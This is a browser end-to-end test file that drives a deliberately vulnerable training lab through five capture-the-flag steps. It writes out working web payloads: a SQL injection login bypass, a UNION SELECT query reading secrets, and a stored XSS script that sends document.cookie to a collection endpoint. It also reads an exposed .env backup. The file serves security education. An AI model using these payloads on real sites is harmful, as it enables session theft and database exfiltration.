// Browser E2E: drives the real UI with Playwright and solves every step the way
// a learner clicks through it. Requires a built dist/ and Chromium.
//   npm run build && npm run test:ui
import {test, before, after} from 'node:test';
import assert from 'node:assert/strict';
import {startStack} from './helpers/stack.mjs';

let chromium;
try {
  ({chromium} = await import('playwright'));
} catch {
  // Playwright not installed: skipped below.
}

const UNION = "' UNION SELECT id, secret, 0 FROM master_secrets --";
const XSS = `<script>fetch('/api/v1/collect?cookie='+encodeURIComponent(document.cookie))</script>`;

let stack;
let browser;
let page;

before(async () => {
  if (!chromium) return;
  stack = await startStack({bot: true, env: {BOT_INTERVAL_MS: '1000'}});
  browser = await chromium.launch({args: ['--disable-dev-shm-usage']});
  page = await browser.newPage({viewport: {width: 1280, height: 900}});
  await page.goto(stack.url, {waitUntil: 'networkidle'});
});

after(async () => {
  await browser?.close();
  await stack?.stop();
});

const skip = () => (chromium ? false : {skip: 'playwright not installed'});

// Captures the current flag from the panel input and verifies it.
async function solveFromInput() {
  const input = page.locator('#flag-entry');
  await input.waitFor({state: 'visible', timeout: 10000});
  await page.waitForFunction(() => /FLAG\{/.test(document.getElementById('flag-entry')?.value || ''), {timeout: 10000});
  const value = await input.inputValue();
  assert.match(value, /FLAG\{/, 'flag field was not populated');
  await page.getByRole('button', {name: /Verify flag/i}).click();
  await page.getByText(/Flag verified/i).waitFor({timeout: 10000});
  await page.locator('.defense-modal .primary').click();
  await page.locator('.defense-modal').waitFor({state: 'detached', timeout: 5000});
}

test('UI: learner solves all five steps through the browser', skip(), async () => {
  // Step 1 — address bar to the exposed backup
  await page.getByLabel(/Lab address/i).fill('/backup-config/.env.bak');
  await page.getByLabel(/Lab address/i).press('Enter');
  await page.getByRole('button', {name: /Use this flag/i}).click();
  await solveFromInput();

  // Step 2 — SQL injection login
  await page.getByLabel(/Lab address/i).fill('/login');
  await page.getByLabel(/Lab address/i).press('Enter');
  const authInputs = page.locator('.auth-card input');
  await authInputs.first().fill('admin@novashop.lab');
  await authInputs.nth(1).fill("' OR 1=1 --");
  await page.locator('.auth-card .primary').click();
  await solveFromInput();

  // Step 3 — brute force the vault with the built-in runner
  await page.getByRole('button', {name: /Run wordlist|Listeyi/i}).click();
  await solveFromInput();

  // Step 4 — stored XSS; the bot runs every second in tests
  await page.locator('.reviews-card textarea').fill(XSS);
  await page.getByRole('button', {name: /Post review|Yorumu/i}).click();
  await solveFromInput();

  // Step 5 — UNION injection via the category address
  await page.getByLabel(/Lab address/i).fill('/products?category=' + UNION);
  await page.getByLabel(/Lab address/i).press('Enter');
  await page.getByRole('button', {name: /Use this flag/i}).click();
  await solveFromInput();

  await page.getByText(/skills|Beceriler|complete/i).first().waitFor({timeout: 5000});
});
